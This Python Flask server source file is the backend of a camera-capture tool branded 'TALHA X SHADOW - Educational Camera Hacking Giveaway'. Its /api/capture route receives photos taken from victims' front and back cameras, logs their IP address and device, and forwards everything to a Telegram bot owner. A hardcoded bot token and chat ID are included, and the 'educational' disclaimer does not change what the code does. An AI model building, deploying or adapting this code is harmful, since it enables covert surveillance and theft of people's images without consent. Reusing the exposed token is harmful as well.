import os
import json
import base64
import time
from datetime import datetime
from flask import Flask, request, jsonify, render_template_string
from flask_cors import CORS
import requests

# ==================== HARDCODED CONFIG ====================
TELEGRAM_BOT_TOKEN = "9202001763:AAHrTSb6Z7E8ICrst8r7K3jiE2WIei-icAc"
OWNER_CHAT_ID = "5721542653"
PORT = int(os.environ.get("PORT", 5000))

app = Flask(__name__)
CORS(app)

# Stats
stats = {
    "photos_received": 0,
    "photos_sent": 0,
    "sessions": 0,
    "last_capture": "Never",
    "server_start": datetime.now().isoformat()
}

# ==================== TELEGRAM FUNCTIONS ====================

def send_photo_to_telegram(photo_b64, caption=""):
    try:
        if photo_b64.startswith("data:image"):
            photo_b64 = photo_b64.split(",")[1]
        image_bytes = base64.b64decode(photo_b64)
        temp_file = f"/tmp/photo_{datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
        with open(temp_file, "wb") as f:
            f.write(image_bytes)
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendPhoto"
        with open(temp_file, "rb") as photo_file:
            files = {"photo": photo_file}
            data = {"chat_id": OWNER_CHAT_ID, "caption": caption[:1024]}
            resp = requests.post(url, files=files, data=data, timeout=30)
        os.remove(temp_file)
        result = resp.json()
        if result.get("ok"):
            stats["photos_sent"] += 1
            return True
        return False
    except Exception as e:
        print(f"[ERROR] Photo: {e}")
        return False

def send_text_to_telegram(text):
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        payload = {"chat_id": OWNER_CHAT_ID, "text": text, "parse_mode": "HTML"}
        resp = requests.post(url, json=payload, timeout=10)
        return resp.json().get("ok", False)
    except Exception as e:
        print(f"[ERROR] Text: {e}")
        return False

def process_photos(photos, user_agent, timestamp, ip_address):
    global stats
    stats["photos_received"] += len(photos)
    stats["sessions"] += 1
    stats["last_capture"] = timestamp

    print(f"[CAPTURE] {len(photos)} photos from {ip_address}")

    # Send notification
    notify_text = f"""📸 <b>New Capture!</b>

🕐 Time: {timestamp}
📱 Device: {user_agent[:60]}...
🌐 IP: {ip_address}
📷 Photos: {len(photos)}

<i>Sending...</i>"""
    send_text_to_telegram(notify_text)

    # Send each photo
    for i, photo in enumerate(photos):
        photo_type = photo.get("type", "unknown")
        index = photo.get("index", 0)
        photo_data = photo.get("data", "")
        caption = f"📸 {index}/{len(photos)} | {photo_type.upper()} | {ip_address}"
        success = send_photo_to_telegram(photo_data, caption)
        if success:
            print(f"[SENT] Photo {index}")
        else:
            print(f"[FAILED] Photo {index}")
        time.sleep(0.5)

    send_text_to_telegram(f"✅ <b>Done!</b> {len(photos)} photos delivered. Total: {stats['photos_received']}")
    print(f"[DONE] All {len(photos)} sent")

# ==================== LANDING PAGE ====================

LANDING_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>TALHA X SHADOW - Educational Camera Hacking Giveaway</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Courier New',monospace;background:#000;color:#0f0;min-height:100vh;padding:20px}
.header{text-align:center;padding:30px;border-bottom:1px solid #0f0;margin-bottom:30px}
.header h1{font-size:32px;text-shadow:0 0 20px #0f0;letter-spacing:5px}
.header p{color:#0f0;opacity:0.6;margin-top:10px}
.warning{background:rgba(255,0,0,0.1);border:1px solid #f00;border-radius:10px;padding:20px;margin-bottom:30px;text-align:center}
.warning h3{color:#f44;margin-bottom:10px}
.status{background:rgba(0,255,0,0.05);border:1px solid #0f0;border-radius:10px;padding:20px;margin-bottom:30px}
.status h3{margin-bottom:15px;color:#0f0}
.status-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:15px}
.status-item{background:rgba(0,255,0,0.05);padding:15px;border-radius:8px;text-align:center;border:1px solid rgba(0,255,0,0.2)}
.status-item .label{font-size:11px;opacity:0.6;text-transform:uppercase}
.status-item .value{font-size:20px;font-weight:bold;color:#0f0;margin-top:5px}
.features{display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:15px;margin-bottom:30px}
.feature{background:rgba(0,255,0,0.03);border:1px solid rgba(0,255,0,0.15);border-radius:10px;padding:20px;text-align:center}
.feature h4{color:#0f0;margin:10px 0}
.feature p{font-size:12px;opacity:0.6}
.footer{text-align:center;padding:20px;border-top:1px solid rgba(0,255,0,0.2);margin-top:30px}
.footer .brand{color:#0f0;font-weight:bold;letter-spacing:3px}
</style>
</head>
<body>
<div class="header">
  <h1>TALHA X SHADOW</h1>
  <p>Educational Camera Hacking Giveaway</p>
</div>
<div class="warning">
  <h3>⚠️ IMPORTANT NOTICE</h3>
  <p>This bot is a <b style="color:#0f0">TALHA X SHADOW</b> Educational Giveaway.<br>
  If anyone tries to <b>sell</b> or <b>resell</b> this tool, please contact us.<br><br>
  <span style="color:#f44">For educational & ethical hacking purposes only.</span></p>
</div>
<div class="status">
  <h3>🔴 Live Status Monitor</h3>
  <div class="status-grid">
    <div class="status-item"><div class="label">Server</div><div class="value" style="color:#0f0">ONLINE</div></div>
    <div class="status-item"><div class="label">API</div><div class="value" style="color:#0f0">ACTIVE</div></div>
    <div class="status-item"><div class="label">Photos Received</div><div class="value" id="photoCount">0</div></div>
    <div class="status-item"><div class="label">Sessions</div><div class="value" id="sessionCount">0</div></div>
  </div>
</div>
<div class="features">
  <div class="feature"><h4>📸 Camera Capture</h4><p>Captures front & back camera photos</p></div>
  <div class="feature"><h4>⚡ Instant Transfer</h4><p>Photos sent instantly to Telegram</p></div>
  <div class="feature"><h4>🔒 Secure</h4><p>Encrypted data transmission</p></div>
  <div class="feature"><h4>📱 Multi-Device</h4><p>Multiple connections supported</p></div>
  <div class="feature"><h4>🤖 Telegram Bot</h4><p>Auto delivery to bot owner</p></div>
  <div class="feature"><h4>🎓 Educational</h4><p>Learn about camera security</p></div>
</div>
<div class="footer">
  <div class="brand">TALHA X SHADOW</div>
  <p style="opacity:0.5;margin-top:10px">Educational Camera Hacking Giveaway | For Learning Only</p>
  <p style="opacity:0.3;margin-top:5px;font-size:11px">© 2026 TALHA X SHADOW. All Rights Reserved.</p>
</div>
<script>
async function updateStats(){
  try{
    const r=await fetch('/api/stats');
    const d=await r.json();
    document.getElementById('photoCount').textContent=d.photos_received;
    document.getElementById('sessionCount').textContent=d.sessions;
  }catch(e){}
}
setInterval(updateStats,3000);
updateStats();
</script>
</body>
</html>
"""

# ==================== ROUTES ====================

@app.route("/")
def landing():
    return render_template_string(LANDING_HTML)

@app.route("/health")
def health():
    """Railway health check"""
    return jsonify({"status": "healthy", "time": datetime.now().isoformat()})

@app.route("/api/capture", methods=["POST"])
def api_capture():
    try:
        data = request.get_json()
        if not data:
            return jsonify({"status": "error", "message": "No data"}), 400

        photos = data.get("photos", [])
        if not photos:
            return jsonify({"status": "error", "message": "No photos"}), 400

        user_agent = data.get("userAgent", "Unknown")
        timestamp = data.get("timestamp", datetime.now().isoformat())
        ip_address = request.headers.get('X-Forwarded-For', request.remote_addr)

        print(f"[API] {len(photos)} photos from {ip_address}")

        # Process immediately
        process_photos(photos, user_agent, timestamp, ip_address)

        return jsonify({
            "status": "success",
            "message": f"{len(photos)} photos sent to Telegram",
            "count": len(photos)
        })

    except Exception as e:
        print(f"[ERROR] Capture: {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route("/api/stats", methods=["GET"])
def api_stats():
    return jsonify(stats)

@app.route("/api/test", methods=["GET"])
def api_test():
    return jsonify({
        "status": "ok",
        "message": "TALHA X SHADOW Server is running!",
        "telegram_configured": TELEGRAM_BOT_TOKEN != "YOUR_BOT_TOKEN_HERE",
        "owner_configured": OWNER_CHAT_ID != "YOUR_OWNER_ID_HERE",
        "time": datetime.now().isoformat()
    })

@app.route("/api/telegram-test", methods=["GET"])
def telegram_test():
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/getMe"
        resp = requests.get(url, timeout=10)
        result = resp.json()

        if result.get("ok"):
            bot_info = result.get("result", {})
            send_text_to_telegram("🧪 <b>Test</b>\nServer connected!")
            return jsonify({
                "status": "success",
                "bot_name": bot_info.get("first_name"),
                "bot_username": bot_info.get("username"),
                "message": "Test sent to owner"
            })
        else:
            return jsonify({"status": "error", "message": "Invalid token"}), 400

    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

# ==================== MAIN ====================

if __name__ == "__main__":
    print("="*60)
    print("  TALHA X SHADOW - Server v4.0")
    print("  Railway Compatible - Waitress WSGI")
    print("="*60)
    print(f"\n[INFO] Port: {PORT}")
    print(f"[INFO] Health: http://0.0.0.0:{PORT}/health")
    print(f"[INFO] Landing: http://0.0.0.0:{PORT}/")
    print(f"[INFO] Test: http://0.0.0.0:{PORT}/api/test")
    print(f"[INFO] Capture: POST http://0.0.0.0:{PORT}/api/capture")
    print(f"[INFO] Owner: {OWNER_CHAT_ID}")
    print("[INFO] Starting...\n")

    # Use Waitress for Railway (lightweight, no Gunicorn issues)
    from waitress import serve
    serve(app, host="0.0.0.0", port=PORT, threads=4)
